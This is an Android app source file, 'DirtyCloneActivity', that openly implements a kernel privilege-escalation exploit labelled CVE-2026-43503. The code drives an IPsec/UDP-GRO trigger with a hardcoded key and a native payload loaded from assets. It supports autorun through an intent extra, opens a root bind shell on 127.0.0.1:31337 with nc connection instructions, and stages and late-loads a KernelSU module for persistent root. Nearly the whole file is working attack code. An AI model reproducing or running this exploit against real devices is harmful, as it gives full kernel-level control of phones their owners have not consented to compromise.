package com.example.dirtyclone;

import android.app.Activity;
import android.net.IpSecAlgorithm;
import android.net.IpSecManager;
import android.net.IpSecTransform;
import android.os.Bundle;
import android.os.Looper;
import android.os.PowerManager;
import android.os.SystemClock;
import android.util.Log;
import android.view.Gravity;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

import com.dirty.clone.Native;

import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.FileReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.DatagramSocket;
import java.net.InetAddress;

/**
 * DirtyClone (CVE-2026-43503) + Automated KernelSU-Next late-load integration.
 */
public final class DirtyCloneActivity extends Activity {
    private static final String STATE_OUTPUT = "dirtyclone.output";
    private static final String STATE_START_ENABLED = "dirtyclone.startEnabled";
    private static final String STATE_RESTORE_ENABLED = "dirtyclone.restoreEnabled";
    private static final String STATE_RUN_CONSUMED = "dirtyclone.runConsumed";
    private static final String PREFS = "dirtyclone.state";
    private static final String PREF_ATTEMPT_BOOT_ID = "attempt.bootId";
    private static final long REQUIRED_BOOT_STABLE_MS = 30_000L;
    private static final long MAX_BOOT_WAIT_MS = 120_000L;

    private static final byte[] GRO_KEY = new byte[] {
            0x53,0x48,0x49,0x46,0x54,0x5f,0x4b,0x45,0x59,0x5f,
            0x50,0x4f,0x43,0x21,0x21,0x21,(byte)0xca,(byte)0xfe,(byte)0xba,(byte)0xbe
    };

    private TextView output;
    private Button startButton;
    private Button restoreButton;
    private Button autoRootButton;
    private volatile Sa heldSa;
    private volatile PowerManager.WakeLock exploitWakeLock;
    private boolean runConsumed;

    private String bootId() {
        try (BufferedReader r = new BufferedReader(
                new FileReader("/proc/sys/kernel/random/boot_id"))) {
            String id = r.readLine();
            return id == null ? null : id.trim();
        } catch (Throwable ignored) {
            return null;
        }
    }

    private boolean attemptAlreadyRecordedForThisBoot() {
        String id = bootId();
        String previous = getSharedPreferences(PREFS, MODE_PRIVATE)
                .getString(PREF_ATTEMPT_BOOT_ID, null);
        return id != null && id.equals(previous);
    }

    private void recordAttemptForThisBoot() {
        String id = bootId();
        if (id != null) {
            getSharedPreferences(PREFS, MODE_PRIVATE)
                    .edit().putString(PREF_ATTEMPT_BOOT_ID, id).apply();
        }
    }

    private String readKernelRelease() {
        try (BufferedReader r = new BufferedReader(new FileReader("/proc/version"))) {
            String line = r.readLine();
            if (line == null) return "";
            // Example: Linux version 5.15.123-android13-8-00064-g3d336... (clang...)
            String[] parts = line.split("\\s+");
            if (parts.length >= 3) return parts[2];
        } catch (Throwable ignored) {}
        return "";
    }

    private String detectKmi(String uname) {
        if (uname == null) return null;
        if (uname.contains("5.15") && uname.contains("android13")) return "android13-5.15";
        if (uname.contains("5.15") && uname.contains("android14")) return "android14-5.15";
        if (uname.contains("6.1") && uname.contains("android14")) return "android14-6.1";
        if (uname.contains("6.6") && uname.contains("android15")) return "android15-6.6";
        if (uname.contains("6.12") && uname.contains("android16")) return "android16-6.12";
        if (uname.contains("6.18") && uname.contains("android17")) return "android17-6.18";
        return null;
    }

    private void preStageKsuModule() {
        try {
            String uname = readKernelRelease();
            String kmi = detectKmi(uname);
            if (kmi == null) {
                report("Pre-stage: unsupported kernel " + uname + "\n");
                return;
            }
            String assetName = "ksu/aarch64_" + kmi + "_kernelsu.ko";
            File sdDir = new File("/sdcard/Download/shark");
            if (!sdDir.exists()) sdDir.mkdirs();
            File dst = new File(sdDir, "kernelsu.ko");
            try (InputStream in = getAssets().open(assetName);
                 OutputStream out = new FileOutputStream(dst)) {
                byte[] buf = new byte[8192];
                int n;
                while ((n = in.read(buf)) != -1) out.write(buf, 0, n);
            }
            report("Pre-staged " + kmi + " -> " + dst.getAbsolutePath()
                    + " (" + dst.length() + " bytes)\n");
        } catch (Throwable t) {
            report("Pre-stage failed: " + t + "\n");
        }
    }

    @Override public void onCreate(Bundle state) {
        super.onCreate(state);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(24, 24, 24, 24);

        TextView title = new TextView(this);
        title.setText("DirtyClone");
        title.setTextSize(20f);
        title.setGravity(Gravity.CENTER);
        root.addView(title);

        TextView sub = new TextView(this);
        sub.setText("CVE-2026-43503 \u2014 untracked app to uid 0 in init");
        sub.setTextSize(12f);
        sub.setGravity(Gravity.CENTER);
        root.addView(sub);

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);

        startButton = new Button(this);
        startButton.setText("Run exploit");
        startButton.setOnClickListener(v -> startExploit());
        row.addView(startButton);

        restoreButton = new Button(this);
        restoreButton.setText("Restore");
        restoreButton.setEnabled(false);
        restoreButton.setOnClickListener(v -> restore());
        row.addView(restoreButton);

        autoRootButton = new Button(this);
        autoRootButton.setText("AutoRoot");
        autoRootButton.setOnClickListener(v -> runAutoRoot(false));
        row.addView(autoRootButton);

        root.addView(row);

        output = new TextView(this);
        output.setTextIsSelectable(true);
        output.setTextSize(11f);
        ScrollView scroll = new ScrollView(this);
        scroll.addView(output);
        root.addView(scroll, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f));

        setContentView(root);

        runConsumed = attemptAlreadyRecordedForThisBoot();

        if (state != null && state.containsKey(STATE_OUTPUT)) {
            output.setText(state.getString(STATE_OUTPUT, ""));
            runConsumed |= state.getBoolean(STATE_RUN_CONSUMED, false);
            startButton.setEnabled(!runConsumed && state.getBoolean(STATE_START_ENABLED, true));
            restoreButton.setEnabled(state.getBoolean(STATE_RESTORE_ENABLED, false));
        } else {
            report("Ready.\n");
        }

        preStageKsuModule();

        if (getIntent() != null && getIntent().getBooleanExtra("autorun", false)) {
            getIntent().removeExtra("autorun");
            root.post(this::startExploit);
        }
        if (getIntent() != null && getIntent().getBooleanExtra("restore", false)) {
            root.post(this::restore);
        }
    }

    @Override protected void onSaveInstanceState(Bundle outState) {
        outState.putString(STATE_OUTPUT, output == null ? "" : output.getText().toString());
        outState.putBoolean(STATE_START_ENABLED, startButton == null || startButton.isEnabled());
        outState.putBoolean(STATE_RESTORE_ENABLED, restoreButton != null && restoreButton.isEnabled());
        outState.putBoolean(STATE_RUN_CONSUMED, runConsumed);
        super.onSaveInstanceState(outState);
    }

    @Override protected void onNewIntent(android.content.Intent intent) {
        super.onNewIntent(intent);
        setIntent(intent);
        if (intent.getBooleanExtra("restore", false)) {
            restore();
        } else if (intent.getBooleanExtra("autorun", false)) {
            startExploit();
        }
    }

    private byte[] readCore() throws Exception {
        try (InputStream in = getAssets().open("dc_payload_core.bin")) {
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            byte[] b = new byte[2048];
            for (int n; (n = in.read(b)) != -1; ) out.write(b, 0, n);
            return out.toByteArray();
        }
    }

    private static final class Sa implements AutoCloseable {
        IpSecTransform transform;
        IpSecManager.UdpEncapsulationSocket encap;
        IpSecManager.SecurityParameterIndex spi;
        public void close() {
            try { if (transform != null) transform.close(); } catch (Throwable ignored) {}
            try { if (spi != null) spi.close(); } catch (Throwable ignored) {}
            try { if (encap != null) encap.close(); } catch (Throwable ignored) {}
        }
    }

    private Sa newSa() throws Exception {
        IpSecManager ipsec = (IpSecManager) getSystemService(IPSEC_SERVICE);
        if (ipsec == null) throw new IllegalStateException("IpSecManager unavailable");
        Sa sa = new Sa();
        sa.encap = ipsec.openUdpEncapsulationSocket();
        InetAddress lo = InetAddress.getByName("127.0.0.1");
        sa.spi = ipsec.allocateSecurityParameterIndex(lo);
        int senderPort;
        try (DatagramSocket s = new DatagramSocket()) {
            senderPort = s.getLocalPort();
        }
        sa.transform = new IpSecTransform.Builder(this)
                .setAuthenticatedEncryption(new IpSecAlgorithm(
                        IpSecAlgorithm.AUTH_CRYPT_AES_GCM, GRO_KEY, 128))
                .setIpv4Encapsulation(sa.encap, senderPort)
                .buildTransportModeTransform(lo, sa.spi);
        return sa;
    }

    private void acquireExploitWakeLock() {
        PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
        if (pm == null) return;
        PowerManager.WakeLock old = exploitWakeLock;
        if (old != null && old.isHeld()) return;
        PowerManager.WakeLock lock = pm.newWakeLock(
                PowerManager.PARTIAL_WAKE_LOCK, "DirtyClone:exploit");
        lock.setReferenceCounted(false);
        lock.acquire();
        exploitWakeLock = lock;
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
    }

    private void releaseExploitWakeLock() {
        PowerManager.WakeLock lock = exploitWakeLock;
        exploitWakeLock = null;
        if (lock != null) {
            try { if (lock.isHeld()) lock.release(); } catch (Throwable ignored) {}
        }
        Runnable clearScreenFlag = () -> {
            try {
                getWindow().clearFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
            } catch (Throwable ignored) {}
        };
        if (Looper.myLooper() == Looper.getMainLooper()) {
            clearScreenFlag.run();
        } else {
            runOnUiThread(clearScreenFlag);
        }
    }

    private boolean bootCompleted() {
        Process p = null;
        try {
            p = Runtime.getRuntime().exec(new String[] {"/system/bin/getprop", "sys.boot_completed"});
            try (BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()))) {
                String value = r.readLine();
                return "1".equals(value == null ? "" : value.trim());
            } finally {
                if (p != null) p.destroy();
            }
        } catch (Throwable ignored) {
            return false;
        }
    }

    private void waitForDeviceSettle() throws InterruptedException {
        boolean reported = false;
        long stableSince = -1L;
        final long waitStarted = SystemClock.elapsedRealtime();
        for (;;) {
            long elapsed = SystemClock.elapsedRealtime();
            long waited = elapsed - waitStarted;
            if (bootCompleted()) {
                if (stableSince < 0L) stableSince = elapsed;
                if (elapsed - stableSince >= REQUIRED_BOOT_STABLE_MS) return;
            } else {
                stableSince = -1L;
            }
            if (!reported) {
                report("Waiting for boot settle (up to "
                        + (MAX_BOOT_WAIT_MS / 1000) + "s)...\n");
                reported = true;
            }
            if (waited >= MAX_BOOT_WAIT_MS) {
                throw new IllegalStateException("device did not reach boot completion");
            }
            Thread.sleep(1000L);
        }
    }

    private void runAutoRoot(boolean preExploitDone) {
        report("\n--- Starting AutoRoot (KSU-Next late-load) ---\n");
        new Thread(() -> {
            try {
                AutoRoot.Result res = AutoRoot.run(
                        getApplicationContext(),
                        line -> report(line + "\n"),
                        preExploitDone
                );
                report("\n=== AutoRoot Summary ===\n"
                        + "Phase: " + res.phase + "\n"
                        + "KMI: " + res.kmi + "\n"
                        + "SELinux path: " + res.selinuxPath + "\n"
                        + "late-load rc: " + res.lateLoadRc + "\n"
                        + "Success: " + res.success + "\n");
            } catch (Throwable t) {
                report("AutoRoot ERROR: " + t + "\n");
                Log.e("DirtyClone", "AutoRoot failed", t);
            }
        }, "autoroot").start();
    }

    private void startExploit() {
        if (runConsumed) {
            report("\nThis boot has already had one DirtyClone attempt; reboot before trying again.\n");
            return;
        }
        runConsumed = true;
        recordAttemptForThisBoot();
        acquireExploitWakeLock();
        startButton.setEnabled(false);
        report("\n--- DirtyClone run ---\n");
        new Thread(() -> {
            boolean live = false;
            boolean attemptCommitted = false;
            try {
                waitForDeviceSettle();
                recordAttemptForThisBoot();
                attemptCommitted = true;
                Sa previous = heldSa;
                heldSa = null;
                if (previous != null) previous.close();
                byte[] core = readCore();
                Sa sa = newSa();
                boolean retainSa = false;
                try {
                    report("SA spi=" + Integer.toHexString(sa.spi.getSpi())
                            + " port=" + sa.encap.getPort() + "\n");
                    String out = Native.nativeGroRelay(
                            sa.encap.getPort(), sa.spi.getSpi(), core, 1);
                    report(out + "\n");
                    live = out != null && out.contains("entry LIVE");
                    if (out != null && (out.contains("entry LIVE")
                            || out.contains("entry WAIT_TIMEOUT"))) {
                        report("in-place restore disabled; reboot to clear the transient patch\n");
                    }
                } finally {
                    if (!retainSa) sa.close();
                }
            } catch (Throwable t) {
                report("ERROR: " + t + "\n");
                Log.e("DirtyClone", "run failed", t);
            } finally {
                releaseExploitWakeLock();
            }
            final boolean ok = live;
            final boolean retryable = !attemptCommitted;
            runOnUiThread(() -> {
                if (retryable) {
                    runConsumed = false;
                    startButton.setEnabled(true);
                    report("\nPreflight did not complete; no exploit attempt was recorded. "
                            + "You can retry without reboot.\n");
                } else {
                    startButton.setEnabled(false);
                }
                restoreButton.setEnabled(false);
                if (ok) {
                    report("\nPayload is live; in-place restore is disabled for stability. Reboot to clear the transient page-cache patch.\n"
                            + "Root shell is listening on 127.0.0.1:31337 (uid 0, u:r:shell:s0).\n"
                            + "  Termux:  toybox nc 127.0.0.1 31337\n"
                            + "  adb:     adb shell 'toybox nc 127.0.0.1 31337'\n");
                }
            });

            if (ok) {
                runAutoRoot(true);
            }
        }, "dirtyclone").start();
    }

    private void restore() {
        restoreButton.setEnabled(false);
        report("\nIn-place restore is disabled for stability. Reboot the device to clear the transient page-cache patch.\n");
    }

    @Override protected void onDestroy() {
        releaseExploitWakeLock();
        Sa previous = heldSa;
        heldSa = null;
        if (previous != null) previous.close();
        super.onDestroy();
    }

    void report(String message) {
        Log.i("DirtyClone", message == null ? "" : message);
        runOnUiThread(() -> output.append(message == null ? "" : message));
    }
}
